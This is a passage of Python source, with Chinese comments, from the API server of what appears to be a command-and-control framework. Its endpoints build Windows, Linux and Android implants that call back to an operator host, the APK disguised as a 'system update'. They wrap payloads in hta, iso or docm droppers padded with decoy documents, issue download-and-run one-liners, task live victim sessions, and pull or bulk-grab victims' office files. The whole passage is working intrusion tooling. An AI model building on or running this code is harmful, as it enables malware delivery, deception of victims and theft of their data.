            name = os.path.basename(urllib.parse.unquote(path[len("/api/bait/"):]))
            fp = os.path.join(bdir, name)
            if method != "DELETE":
                return h._send(405, {"error": "只支持 DELETE"})
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "诱饵不存在: %s" % name})
            try:
                os.remove(fp)
            except OSError as exc:
                return h._send(500, {"error": "删除失败: %s" % exc})
            return h._send(200, {"deleted": name})

        if path.startswith("/api/payloads/"):
            pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            name = os.path.basename(urllib.parse.unquote(path[len("/api/payloads/"):]))
            fp = os.path.join(pdir, name)
            # ?purge=1：只删不传。
            #
            # 前端下载改成 fetch + Blob 之后，字节已经在页面里拿到了，
            # 此时它只需要「通知服务器删副本」。如果还复用带 body 的下载
            # 接口，就会把整份产物再传一遍（白耗一遍带宽），而且第二次
            # 传输失败还会被误判成「下载失败」。所以拆出一个纯删除动作。
            #
            # 与 ?delete=1 的区别：
            #   ?purge=1   现在就删（前端已确认拿到字节）
            #   ?delete=1  传完字节后按 grace 排期删（兼容旧的 <a download> 用法）
            if (qs.get("purge") or ["0"])[0] in ("1", "true", "yes"):
                if not name or not os.path.isfile(fp):
                    return h._send(404, {"error": "载荷不存在: %s" % name})
                self.cancel_delete(fp)
                try:
                    os.remove(fp)
                except OSError as exc:
                    return h._send(500, {"error": "删除失败: %s" % exc})
                return h._send(200, {"deleted": name})
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "载荷不存在: %s" % name})
            ok = h._stream_path(fp, name)
            # ?delete=1：取走后在宽限期结束时删掉服务端副本。
            # 语义是「服务器只当构建机，产物不该长期留盘」。
            #
            # 不能写完 socket 立刻删。迅雷/IDM 这类下载器接管 <a download>
            # 后会自己再发一次甚至多次分段请求，首次响应写完就 unlink 的话
            # 那一轮撞 404，而服务器上文件已经没了。
            # 所以只安排删除，真正 unlink 交给 schedule_delete 的定时器，
            # 宽限期内再被取一次就重置倒计时。
            # 删的是磁盘副本，不影响 build 记录：植入体连回时校验
            # (server_pub, build_token)，与磁盘文件无关。
            #
            # ok=False 表示客户端中途断了，字节没送达。此时不排期删除：
            # 操作员手上没有产物，服务端还把它删了就是凭空消失。
            if ok and (qs.get("delete") or ["0"])[0] in ("1", "true", "yes"):
                # 夹到 5..3600 秒。裸 int() 对 ?grace=abc 会抛 ValueError
                # 冒到 dispatch 变成 500（而这是操作员手输的参数，不是
                # 服务端错误）；负数和 0 会让定时器立刻触发，等价于
                # 「文件刚发完就被删」。
                delay = _int((qs.get("grace") or ["120"])[0], 120, 5, 3600)
                self.schedule_delete(fp, delay)
            else:
                # 不带 delete 的请求说明有人还想保留它（例如列表里点下载），
                # 顺手撤掉之前排的删除任务，避免「我明明点了下载却还是没了」。
                self.cancel_delete(fp)
            return

        if path == "/api/payloads":
            pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            items = []
            if os.path.isdir(pdir):
                for n in sorted(os.listdir(pdir)):
                    fp = os.path.join(pdir, n)
                    if not os.path.isfile(fp):
                        continue
                    # 操作员上传的文件（up_ 前缀）保留原扩展名，可能不是
                    # exe/pyz/apk，但既然是他自己选的载荷，就该出现在列表里。
                    if not (n.lower().endswith((".exe", ".py", ".apk"))
                            or n.lower().startswith("up_")):
                        continue
                    st = os.stat(fp)
                    meta = _classify_payload(n, st.st_size)
                    # st_mtime 是 float，某些文件系统（FAT32 / 网络盘 /
                    # 时间戳被写坏的产物）会返回 inf 或 NaN，int() 直接
                    # 抛 OverflowError / ValueError，整个 /api/payloads
                    # 变 500，下拉框空白。夹到合理区间兜住。
                    mt = st.st_mtime
                    if not (mt == mt) or mt in (float("inf"), float("-inf")):
                        mt = 0
                    items.append({"name": n, "path": fp, "size": st.st_size,
                                  "mtime": int(mt), **meta})
            # 排序：可用的在前，同组内新的在前，操作员打开下拉第一眼
            # 就该看到「能直接用的那几个」，而不是测试残留。
            items.sort(key=lambda x: (x["junk"], -x["mtime"]))
            return h._send(200, {"payloads": items, "dir": pdir})

        # --------------------------------------------------- 投递文件生成 --
        if path == "/api/deliver/kinds" and method == "GET":
            from . import delivery
            return h._send(200, {
                "kinds": [{"kind": k, "desc": v}
                          for k, v in delivery.KINDS.items()],
                "groups": [{"title": t,
                            "items": [{"kind": k, "title": n, "hint": d}
                                      for k, n, d in items]}
                           for t, items in delivery.GROUPS],
            })

        if path == "/api/upload" and method == "POST":
            return self._upload(h, h._body())

        if path == "/api/bait" and method == "GET":
            # 诱饵真文件列表：payloads/_bait 下操作员上传的原始文档，
            # 用于 iso/zip 的诱饵目录（让包看起来像真实资料）。
            bdir = os.path.join(os.path.dirname(self.cfg.path), "payloads", "_bait")
            files = []
            if os.path.isdir(bdir):
                for n in sorted(os.listdir(bdir)):
                    fp = os.path.join(bdir, n)
                    if os.path.isfile(fp):
                        files.append({"name": n, "size": os.path.getsize(fp)})
            return h._send(200, {"files": files, "dir": bdir})

        if path == "/api/deliver" and method == "POST":
            return self._deliver(h, h._body())

        if path == "/api/share" and method == "POST":
            # 为已存在的产物补发一次性下载票据 + 一行命令。
            # 场景：载荷是之前构建的，不想重新构建（重新构建会换 build_id，
            # 已在线的会话就断了），只想再拿一个能直接跑的链接。
            body = h._body()
            name = body.get("name") or ""
            if not name:
                return h._send(400, {"error": "缺少 name"})
            base = os.path.join(os.path.dirname(self.cfg.path), "payloads")
            fp = os.path.join(base, os.path.basename(name))
            if not os.path.isfile(fp):
                # 允许只传主干名（yj_win_ol），自动补后缀。
                # 构建响应里 name 是不带后缀的，操作员拿它来换链接是
                # 最自然的用法；只认全名会回一个看起来像「文件没了」的
                # 404，实际只是少打了 .exe。
                for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
                    cand = os.path.join(base, os.path.basename(name) + ext)
                    if os.path.isfile(cand):
                        fp = cand
                        name = os.path.basename(cand)
                        break
            if not os.path.isfile(fp):
                return h._send(404, {"error": "产物不存在: %s" % name})
            # ttl/uses 来自 JSON，类型不可信：前端可能传 "600"（字符串）、
            # null、甚至 "abc"。_int 会把无法解析的值回退到默认值并夹紧
            # 到合法区间，负数 ttl 会让票据签出来就是 404，超大 uses
            # 等于把链接变成永久公开下载点。
            ttl = _int(body.get("ttl"), 600, 60, 7 * 24 * 3600)
            uses = _int(body.get("uses"), 3, 1, 200)
            # 按后缀判形态。原来只区分 .py / 其他，APK 会被当成 Windows
            # 产物、套上 powershell 一行命令，在安卓上完全不可执行。
            low = name.lower()
            if low.endswith(".apk"):
                kind = "android"
            elif low.endswith(".py"):
                kind = "linux"
            else:
                kind = "windows"
            res = {"name": name, "size": os.path.getsize(fp)}
            res.update(self._attach_oneliner(h, {"path": fp}, kind,
                                             ttl=ttl, uses=uses))
            return h._send(200, _jsonable(res))

        # ----------------------------------------------------- 文件传输 --
        if path == "/api/pull" and method == "POST":
            body = h._body()
            if not body.get("session") or not body.get("path"):
                return h._send(400, {"error": "缺少 session / path"})
            from . import transfer
            try:
                r = transfer.fetch_remote(srv, body["session"], body["path"],
                                          name=body.get("name") or None,
                                          timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/push" and method == "POST":
            body = h._body()
            if not body.get("session") or not body.get("remote"):
                return h._send(400, {"error": "缺少 session / remote"})
            from . import transfer
            try:
                r = transfer.push_local(srv, body["session"],
                                        body.get("local") or "",
                                        body["remote"],
                                        timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/grab" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from . import transfer
            try:
                r = transfer.grab_and_pull(
                    srv, body["session"],
                    body.get("patterns") or "*.docx;*.xlsx;*.pdf",
                    root=body.get("root") or "",
                    max_mb=_int(body.get("max_mb"), 50, 1, 2048),
                    timeout=_int(body.get("timeout"), 600, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/collect" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from . import transfer
            try:
                r = transfer.collect_report(
                    srv, body["session"],
                    scope=body.get("scope") or "basic",
                    timeout=_int(body.get("timeout"), 300, 5, 3600),
                    save=bool(body.get("save", True)))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))

        if path == "/api/stats":
            sessions = srv.registry.all()
            return h._send(200, {
                "sessions": len(sessions),
                "alive": sum(1 for s in sessions if s.alive),
                "builds": len(srv.store.list_builds()),
                "tasks": srv.store.count_tasks(),
                "ts": now_ms(),
            })

        if path == "/api/env":
            # 控制台「回连地址」的数据源。
            # 操作员通常不知道自己的局域网 IP 是什么，让人手填是最蠢的设计。
            # 这里把本机所有可用 IPv4 列出来，前端做候选；同时给出配置里的
            # 默认回连域名，前端只在输入框为空时才填它，不覆盖手填内容。
            #
            # ports 必须把服务端实际在监听的传输端口一起给出。硬编码 8443
            # 而部署脚本把 TCP 改到 18443 时，生成的载荷全在连空端口，
            # 表现是双击运行了但永远不上线。前端现在直接读 default_port。
            return h._send(200, {
                "ips": _local_ips(),
                "host": socket.gethostname(),
                "default_host": srv.cfg.get("default_payload_host") or "",
                "default_port": srv.cfg.tcp_port,
                "ports": {"tcp": srv.cfg.tcp_port,
                          "http": srv.cfg.http_port,
                          "api": srv.cfg.api_port},
                # 各形态载荷的真实体积（字节）。构建成功时由 common.sizes
                # 写盘，这里原样给出去，前端自己换算成 KB/MB。
                # 以前这些数字是手写死在页面上的，载荷一变大就变成假话，
                # 而且改的人永远记不住。现在构建过什么就显示什么。
                "sizes": _payload_sizes(srv),
            })

        # ---------------------------------------------------- v2 图形界面 --
        # 这一层是给外部图形化分控写的。和上面的 /api/* 相比只有三点不同：
        #
        #   1. 语义稳定。上面的接口是跟着控制台页面长的，页面改了接口就改；
        #      这里的字段一旦出去就得一直能用，图形界面可以独立升级。
        #   2. 一次给够。列表接口把 GUI 一屏要的东西全塞进一个响应，
        #      不让前端为了画一个会话卡片去连打三个接口。
        #   3. 自带发现。GET /api/v2 返回全部端点清单和字段说明，
        #      接入方不需要读源码或者看文档。
        #
        # 认证和 /api/* 完全一样，Bearer token，走同一套 _auth()。
        if path == "/api/v2" or path == "/api/v2/":
            return h._send(200, self._v2_index())

        if path == "/api/v2/state":
            # 一屏所需的全部状态，给「连上就能画」的客户端用。
            return h._send(200, self._v2_state(srv))

        if path == "/api/v2/sessions":
            return h._send(200, {"sessions": [
                self._v2_session(s) for s in srv.registry.all()]})

        if path.startswith("/api/v2/sessions/"):
            parts = path.split("/")
            sid = parts[4] if len(parts) > 4 else ""
            sess = srv.registry.get(sid)
            if not sess:
                raise KeyError("会话不存在: " + sid)
            if method == "DELETE":
                srv.registry.remove(sid, "operator kill")
                srv.store.mark_dead(sid)
                return h._send(200, {"ok": True, "id": sid})
            return h._send(200, self._v2_session(sess))

        if path == "/api/v2/commands":
            # 能力清单。GUI 靠它决定「这台机器上哪些按钮该亮」。
            # 不同载荷轨支持的命令差得很远（C# 94 条，Python 48 条），
            # 前端拿一份统一列表去渲染，点下去才发现不支持，体验很差。
            return h._send(200, {"commands": _v2_commands(),
                                 "groups": _v2_command_groups()})

        if path == "/api/v2/task" and method == "POST":
            # 下发命令。和 /api/task 的差别是支持 wait：
            # wait>0 时同步等到任务结束再把输出一起返回，省掉前端
            # 「发一条、轮询 N 次、再取输出」这三步。
            body = h._body()
            sid = body.get("session")
            cmd = body.get("cmd")
            if not sid or not cmd:
                return h._send(400, {"error": "缺少 session / cmd"})
            args = body.get("args") or {}
            if not isinstance(args, dict):
                return h._send(400, {"error": "args 必须是对象"})
            if "data_b64" in args:
                try:
                    args = dict(args)
                    args["data"] = base64.b64decode(args.pop("data_b64"))
                except Exception as exc:
                    return h._send(400, {"error": "data_b64 解码失败: %s" % exc})
            tid = srv.task(sid, cmd, args)
            wait = _int(body.get("wait"), 0, 0, 300)
            if wait <= 0:
                return h._send(200, {"task_id": tid, "session": sid,
                                     "cmd": cmd, "status": 0})
            from . import transfer
            try:
                status, out = transfer._wait_task(srv, tid, timeout=wait)
            except transfer.TransferError as exc:
                # 等超时了。这里仍然回 200 而不是 4xx：任务本身是下发成功的，
                # 只是还没回结果，GUI 拿 done=False 自己决定要不要继续轮询。
                # 回 4xx 会让前端以为「命令没发出去」，重复下发同一条命令。
                return h._send(200, {"task_id": tid, "session": sid, "cmd": cmd,
                                     "status": 1, "output": "",
                                     "done": False, "error": str(exc)})
            return h._send(200, {"task_id": tid, "session": sid, "cmd": cmd,
                                 "status": status, "output": _txt(out),
                                 "done": status in (2, 3)})

        if path == "/api/v2/tasks":
            sid = (qs.get("session") or [None])[0] or None
            lim = _int((qs.get("limit") or ["100"])[0], 100, 1, 1000)
            with_out = (qs.get("output") or ["0"])[0] in ("1", "true", "yes")
            rows = srv.store.list_tasks(sid, limit=lim, with_output=with_out)
            for t in rows:
                if with_out and t.get("output"):
                    t["output"] = _txt(t["output"])
            return h._send(200, {"tasks": [_jsonable(t) for t in rows]})

        if path.startswith("/api/v2/tasks/"):
            tid = _int(path.rsplit("/", 1)[-1], 0)
            t = srv.store.get_task(tid)
            if not t:
                raise KeyError("任务不存在: " + str(tid))
            t["output"] = _txt(t.get("output"))
            if isinstance(t.get("args"), (bytes, bytearray, memoryview)):
                try:
                    t["args"] = codec.unpack(bytes(t["args"]))
                except Exception:
                    t["args"] = {}
            return h._send(200, _jsonable(t))

        if path == "/api/v2/builds":
            if method == "GET":
                return h._send(200, {"builds": srv.store.list_builds()})
            body = h._body()
            if not isinstance(body, dict):
                return h._send(400, {"error": "请求体必须是 JSON 对象"})
            # 先卡类型再取 .strip()。传 {"host": 123} 时 123 没有 strip，
            # 会抛 AttributeError 落到外层通用 except 变成 500，
            # 调用方看到的是"服务器出错"而不是"你参数传错了"。
            for k in ("host", "name", "lang", "icon", "pkg", "label"):
                v = body.get(k)
                if v is not None and not isinstance(v, str):
                    return h._send(400, {"error": "%s 必须是字符串" % k})
            if not (body.get("host") or "").strip():
                body["host"] = srv.cfg.get("default_payload_host") or ""
            lang = (body.get("lang") or "cs").strip().lower()
            if lang == "cs":
                from .cs_builder import build_cs
                body.setdefault("icon", "")
                body.setdefault("console", False)
                result = build_cs(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "windows")
                return h._send(200, _jsonable(result))
            if lang == "apk":
                from .android_builder import build_apk
                body.setdefault("pkg", "com.android.systemupdate")
                body.setdefault("label", "系统更新")
                result = build_apk(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "android")
                return h._send(200, _jsonable(result))
            if lang in ("linux", "sh", "elf"):
                from .linux_builder import build_linux
                result = build_linux(srv, body)
                self.cancel_pending_for(result.get("name") or body.get("name") or "")
                self._attach_oneliner(h, result, "linux")
                return h._send(200, _jsonable(result))
            return h._send(400, {"error": "未知 lang=%s，可选 cs / linux / apk" % lang})

        if path == "/api/v2/stats":
            return h._send(200, self._v2_state(srv)["stats"])

        raise KeyError("未知接口: %s" % path)

    # -------------------------------------------------------- v2 图形界面 --
    def _v2_session(self, s):
        """把一个会话摊平成 GUI 直接能用的形状。

        比 info() 多三样东西：
          * host_label   —— 人看的名字。主机名和用户名都为空时（APK 早期
                            版本、刚注册还没上报 env）显示成「未知主机」，
                            而不是让表格里出现一行空白。
          * idle_ms      —— 距上次心跳多久。GUI 拿它上色，比自己去减
                            时间戳省事，也避免客户端时钟不准算出负数。
          * can          —— 这台机器支持哪些能力。前端据此禁用按钮，
                            不用先发一条命令再吃一个「未知命令」。
        """
        d = _jsonable(s.info())
        d["host_label"] = (s.hostname or s.ip or "未知主机")
        if s.username:
            # C# 上报的 username 已经是「域\用户」；工作机组里域就等于主机名，
            # 1.0.1 线上因此出现过 DESKTOP-XXX\DESKTOP-XXX\user 这种重复前缀。
            uname = str(s.username)
            d["host_label"] = uname if "\\" in uname else "%s\\%s" % (
                s.hostname or s.ip, uname)
        d["idle_ms"] = max(0, now_ms() - (s.last_seen or 0))
        d["alive"] = bool(s.alive)
        d["can"] = _v2_caps_for(s)
        return d

    def _v2_state(self, srv):
        """一屏所需的全部状态，一个响应给完。

        图形界面刚连上时最想要的就是这个：有多少会话、哪些活着、
        最近跑了什么、统计数字。原来得连打 /api/sessions、/api/tasks、
        /api/stats 三个接口，任何一次失败页面就是半截的。
        """
        sessions = srv.registry.all()
        alive = [s for s in sessions if s.alive]
        tasks = srv.store.list_tasks(None, limit=50)
        return {
            "server": self.cfg.server_name,
            "ts": now_ms(),
            "sessions": [self._v2_session(s) for s in sessions],
            "tasks": [_jsonable(t) for t in tasks],
            "stats": {
                "sessions": len(sessions),
                "alive": len(alive),
                "builds": len(srv.store.list_builds()),
                "tasks": srv.store.count_tasks(),
                "ts": now_ms(),
            },
            "ports": {"tcp": self.cfg.tcp_port,
                      "http": self.cfg.http_port,
                      "api": self.cfg.api_port},
        }

    def _v2_index(self):
        """端点自述。接入方 GET 一下就知道有什么、怎么调。

        写这个的动机很实际：图形界面不是我写的，对方拿到一个空接口
        列表只能来问。把端点、方法、参数、返回字段都摆在这里，
        接入方照着拼就行，也不用担心文档和代码不同步——它就是代码。
        """
        return {
            "api": "yitian",
            "version": 2,
            "server": self.cfg.server_name,
            "auth": "Authorization: Bearer <token>",
            "endpoints": [
                {"method": "GET", "path": "/api/v2",
                 "desc": "本清单"},
                {"method": "GET", "path": "/api/v2/state",
                 "desc": "一屏全量状态：会话 + 最近任务 + 统计",
                 "returns": ["server", "ts", "sessions", "tasks", "stats", "ports"]},
                {"method": "GET", "path": "/api/v2/sessions",
                 "desc": "会话列表",
                 "returns": ["sessions[]"]},
                {"method": "GET", "path": "/api/v2/sessions/<id>",
                 "desc": "单个会话详情"},
                {"method": "DELETE", "path": "/api/v2/sessions/<id>",
                 "desc": "踢掉会话（只摘出列表，不影响目标机上的进程）"},
                {"method": "GET", "path": "/api/v2/commands",
                 "desc": "命令清单与分组，含每条命令属于哪个载荷轨",
                 "returns": ["commands", "groups"]},
                {"method": "POST", "path": "/api/v2/task",
                 "desc": "下发命令",
                 "body": {"session": "会话 id", "cmd": "命令名",
                          "args": "参数对象，可选",
                          "wait": "0~300 秒，>0 时同步等结果"},
                 "returns": ["task_id", "session", "cmd", "status", "output"]},
                {"method": "GET", "path": "/api/v2/tasks?session=&limit=&output=1",
                 "desc": "任务列表"},
                {"method": "GET", "path": "/api/v2/tasks/<id>",
                 "desc": "单个任务详情，含输出正文"},
                {"method": "GET", "path": "/api/v2/builds",
                 "desc": "构建记录"},
                {"method": "POST", "path": "/api/v2/builds",
                 "desc": "生成载荷",
                 "body": {"lang": "cs | linux | apk", "host": "回连域名或 IP",
                          "port": "回连端口", "name": "产物名"}},
                {"method": "GET", "path": "/api/v2/stats",
                 "desc": "只要统计数字"},
            ],
            "events": {
                "transport": "WebSocket",
                "path": "/ws?token=<token>",
                "kinds": ["hello", "session_new", "session_lost",
                          "session_update", "task_new", "task_output", "task_done"],
                "note": "消息格式 {kind, data}，与 v1 控制台共用同一条推送通道",
            },
            "notes": [
                "所有时间戳是毫秒",
                "跨域已放开（Access-Control-Allow-Origin: *），"
                "鉴权只认 Bearer token，不带 token 一律 401",
                "任务 status: 0=排队 1=已下发 2=成功 3=失败",
            ],
        }

    # ---------------------------------------------------------- 文件浏览 --
    def _ls(self, h, body):
        """把植入体的 `ls` 文本回显解析成结构化条目。

        为什么不新增一个 JSON 命令：
            C# 轨（44KB 静态产物）和 APK 轨都已经实现了 ls，再让它们各
            多吐一份 JSON 就得重新编译、重新投递全部样本。服务端解析这
            4 列固定格式成本极低，兼容性最好。

        格式（三轨一致）：
            d     1048576  2026-01-02 03:04  name
            -          12  2026-01-02 03:04  name
        """
        srv = self.server
        sid = body["session"]
        path = (body.get("path") or "").strip()

        sess = srv.registry.get(sid)
        if not sess:
            return h._send(404, {"error": "会话不存在"})

        # 目标机的「当前目录」只能靠 pwd 问出来，服务端不维护它。
        # Python 轨有 _cmd_pwd，C# / APK 轨也有；万一某轨没实现，
        # 退回 "." 让目标机按自己的 CWD 解释，而不是直接报错。
        from . import transfer
        cwd = path
        if not cwd:
            try:
                tid = srv.task(sid, "pwd", {})
                st, blob = transfer._wait_task(srv, tid, timeout=60)
                if st == 2:
                    cwd = _txt(blob).strip().splitlines()[-1].strip()
            except Exception:
                cwd = ""

        tid = srv.task(sid, "ls", {"path": cwd or "."})
        from . import transfer
        try:
            status, blob = transfer._wait_task(srv, tid, timeout=90)
        except transfer.TransferError as exc:
            return h._send(400, {"error": str(exc)})

        text = _txt(blob)
        if status != 2:
            return h._send(400, {"error": text.strip()[:400] or "ls 失败"})

        entries = []
        for line in text.splitlines():
            line = line.rstrip()
            if not line.strip():
                continue
            # 日期列自带一个空格（"2026-01-02 03:04"），所以必须切 5 段
            # 而不是 4 段，否则时间会粘到文件名上。
            parts = line.split(None, 4)
            if len(parts) < 5:
                entries.append({"name": line.strip(), "dir": False, "size": 0,
                                "mtime": "", "raw": line})
                continue
            kind, size, date, clock, name = parts
            is_dir = kind.startswith("d")
            try:
                size_i = int(size)
            except ValueError:
                size_i = 0
            entries.append({
                "name": name.strip(),
                "dir": is_dir,
                "size": 0 if is_dir else size_i,
                "mtime": (date + " " + clock).strip(),
                "raw": line,
            })

        # 目录优先、再按名字排序，和资源管理器观感一致
        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        return h._send(200, {"path": cwd or ".", "entries": entries,
                             "task_id": tid, "raw": text})

    # -------------------------------------------------------- 投递文件生成 --
    # ------------------------------------------------------------ 上传 --
    def _upload(self, h, body):
        """接收操作员本机文件，落盘到服务器，供投递模块当载荷/诱饵用。

        为什么用 base64 JSON 而不是 multipart/form-data
            Handler._body() 的契约是「Content-Length + json.loads」，全站
            十几个端点都依赖它。为了一个上传接口把 _body() 改成 multipart
            解析器，风险面远大于收益（边界解析、分块、文件名编码全是坑）。
            base64 只是把线上体积放大 33%，而实际载荷在 100 KB ~ 9 MB 量级，
            浏览器 fetch 一次传完毫无压力。

        两种用途（role）
            payload  可执行载荷（exe/pyz/apk…），投递时被包进外壳
            bait     诱饵真文件（pdf/docx/xlsx/图片…），原样放进 iso/zip 的
                     诱饵目录，目标解压后看到一份真实合同/发票。
                     会自然认为整个包都是正常资料
        """
        name = os.path.basename((body.get("name") or "").strip())
        data_b64 = body.get("data") or ""
        role = (body.get("role") or "payload").lower()
        if not name or not data_b64:
            return h._send(400, {"error": "缺少 name / data"})

        try:
            blob = base64.b64decode(data_b64, validate=False)
        except Exception as exc:
            return h._send(400, {"error": "base64 解码失败: %s" % exc})
        if not blob:
            return h._send(400, {"error": "文件为空"})
        if len(blob) > 96 * 1024 * 1024:
            return h._send(413, {"error": "文件过大（上限 96 MB）"})

        root = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(root, exist_ok=True)

        if role == "bait":
            dst_dir = os.path.join(root, "_bait")
        else:
            dst_dir = root
        os.makedirs(dst_dir, exist_ok=True)

        # 落盘名：保留原文件名（操作员要能认出来），前面加短前缀避免
        # 覆盖服务器上已有的构建产物，也避免同名上传互相踩。
        safe = re.sub(r"[^\w.\-()\u4e00-\u9fff ]+", "_", name)[:120]
        stored = ("up_%s_%s" % (_tag8(), safe)) if role != "bait" else safe
        dst = os.path.join(dst_dir, stored)
        with open(dst, "wb") as fh:
            fh.write(blob)

        rel = os.path.relpath(dst, root).replace("\\", "/")
        return h._send(200, {"ok": True, "name": stored, "rel": rel,
                             "role": role, "size": len(blob),
                             "path": dst})

    # ------------------------------------------------------------ 投递 --
    def _deliver(self, h, body):
        """网页端一键生成投递形态（hta/iso/docm/...）。

        与 CLI 的 `deliver` 子命令同源，都是调 delivery.deliver()。
        区别只在载荷来源：网页端要么复用 payloads 目录里已有的 exe，
        要么现场编一个 C#（3-8 秒，可接受）；Python 轨要 1-2 分钟，
        走同步 HTTP 请求会顶到浏览器超时，所以不在这里提供。
        """
        srv = self.server
        kind = (body.get("kind") or "hta").lower()

        from . import delivery
        if kind not in delivery.KINDS:
            return h._send(400, {"error": "不支持的形态: %s" % kind,
                                 "available": sorted(delivery.KINDS)})

        out_dir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        os.makedirs(out_dir, exist_ok=True)

        # 1) 拿载荷 exe
        exe_path = (body.get("exe") or "").strip()
        built = None
        if not exe_path:
            host = (body.get("host") or "").strip()
            # 同样补默认域名。这里原本直接 400，投递面板一旦漏传 host
            # 整条路就断了，而默认域名明明是配置里现成的。
            if not host:
                host = (self.cfg.get("default_payload_host") or "").strip()
            if not host:
                return h._send(400, {"error": "要么选一个已有载荷，要么填主机地址现场编译"})
            lang = (body.get("lang") or "cs").lower()
            if lang != "cs":
                return h._send(400, {"error": "网页端现场编译只支持 cs（C# 约 3-8 秒）；"
                                              "Python 轨耗时 1-2 分钟，请用 CLI 的 deliver"})
            name = (body.get("name") or ("yj_" + os.urandom(3).hex())).strip()
            spec = {
                "name": name,
                "host": host,
                "port": _int(body.get("port"), 8443, 1, 65535),
                "transport": body.get("transport") or "tcp",
                "mode": body.get("mode") or "session",
                "sleep": _int(body.get("sleep"), 5, 1, 86400),
                "jitter": _int(body.get("jitter"), 20, 0, 90),
                "icon": "",
                "console": False,
            }
            if body.get("dns_domain"):
                spec["dns_domain"] = body["dns_domain"]
            from .cs_builder import build_cs
            try:
                built = build_cs(srv, spec)
            except Exception as exc:
                return h._send(500, {"error": "编译载荷失败: %s" % exc})
            exe_path = built["path"]

        if exe_path:
            # 收敛到 payloads 目录：body 里的 exe 是操作员可控字符串，
            # 早期允许绝对路径直通 → 任意文件读取（把服务器任意文件
            # 打进投递包再下载回来）。见 _confine 的注释。
            confined = _confine(out_dir, exe_path)
            if confined is None:
                return h._send(400, {"error": "非法的载荷路径: %s" % exe_path})
            exe_path = confined
        if not os.path.exists(exe_path):
            return h._send(400, {"error": "载荷不存在: %s" % exe_path})

        # 2) 包成目标形态
        kw = {}
        if kind in ("iso", "img", "zip"):
            kw["vol"] = body.get("vol") or "DATA"
            kw["decoy"] = body.get("decoy") or "资料"
            kw["with_icon"] = True
            kw["kind_icon"] = body.get("icon_kind") or "folder"
            # 诱饵真文件：操作员上传到 payloads/_bait 的原件，原样塞进镜像/压缩包
            bn = (body.get("bait") or "").strip()
            if bn:
                # 同 exe：绝对路径直通等于任意文件读取。
                bp = _confine(os.path.join(out_dir, "_bait"), bn)
                if bp and os.path.isfile(bp):
                    kw["bait"] = bp
        if kind == "url" or kind == "reg":
            if body.get("unc"):
                kw["unc"] = body["unc"]
        if kind == "docm":
            if body.get("cmd"):
                kw["cmd"] = body["cmd"]
        if kind in ("hta", "htm"):
            kw["title"] = body.get("title") or body.get("display") or "文档"

        try:
            res = delivery.deliver(exe_path, out_dir, kind=kind,
                                   name=body.get("display") or None, **kw)
        except Exception as exc:
            return h._send(500, {"error": "生成失败: %s" % exc})

        res["artifact_name"] = os.path.basename(res["artifact"])
        res["payload"] = os.path.basename(exe_path)
        if built:
            res["built"] = {"name": built.get("name"), "size": built.get("size")}
        return h._send(200, _jsonable(res))

    # ------------------------------------------------------------ 控制台 --
    def _console(self, h):
        p = os.path.join(os.path.dirname(os.path.abspath(__file__)), "console.html")
        if not os.path.exists(p):
            return h._send(404, {"error": "console.html 缺失"})
        with open(p, "rb") as fh:
            body = fh.read()
        h.send_response(200)
        h.send_header("Content-Type", "text/html; charset=utf-8")
        h.send_header("Content-Length", str(len(body)))
        h.send_header("Cache-Control", "no-store")
        h.send_header("Content-Security-Policy", h._CSP)
        h.end_headers()
        h.wfile.write(body)

    # ------------------------------------------------------------ WebSocket --
    def _ws_upgrade(self, h):
        key = h.headers.get("Sec-WebSocket-Key")
        if not key:
            return h._send(400, {"error": "缺少 Sec-WebSocket-Key"})
        # WS 也要求 token（query 或 header）
        q = urllib.parse.parse_qs(urllib.parse.urlparse(h.path).query)
        tok = (q.get("token") or [""])[0] or h.headers.get("Authorization", "")[7:]
        if not _ct_eq(tok, self.token):
            return h._send(401, {"error": "未授权"})

        h.send_response(101, "Switching Protocols")
        h.send_header("Upgrade", "websocket")
        h.send_header("Connection", "Upgrade")
        h.send_header("Sec-WebSocket-Accept", ws_accept_key(key))
        h.end_headers()

        # 这里刻意不设 settimeout。早先版本为了防「半开连接把广播线程
        # 拖死」给连接设了 10 秒写超时，但 Python 的 socket 超时对读和写
        # 是同一个设置，空闲的控制台每 10 秒就会在 recv 上抛一次超时。
        # 表现为「面板每 10 秒掉线重连一次」。防阻塞的正确做法是在写之前
        # 用 select 探可写性（见 _broadcast），而不是给整条连接设超时。

        with self._ws_lock:
            self._ws_clients.append((h.connection, h.wfile))
        try:
            self._broadcast("hello", {"server": self.cfg.server_name})
            reader = WsReader(h.rfile)
            while True:
                try:
                    opcode, data = reader.recv()
                except ConnectionError:
                    break
                if opcode == 8:
                    break
                if opcode == 9:
                    h.wfile.write(ws_encode(data, 10))
                    h.wfile.flush()
                # 操作员消息目前仅用于心跳/订阅，忽略内容
        except Exception:
            pass
        finally:
            with self._ws_lock:
                me = (h.connection, h.wfile)
                if me in self._ws_clients:
                    self._ws_clients.remove(me)


def _tag8():
    """8 位十六进制短标记，用于上传文件去重命名。"""
    return base64.b16encode(os.urandom(4)).decode("ascii").lower()


def _classify_payload(name, size):
    """给载荷打语义标签，让控制台下拉不再是「一堆看不懂的文件名」。

    历史包袱：payloads 目录里混着历次调试产物（t1~t6、v2/v3/v4、final、
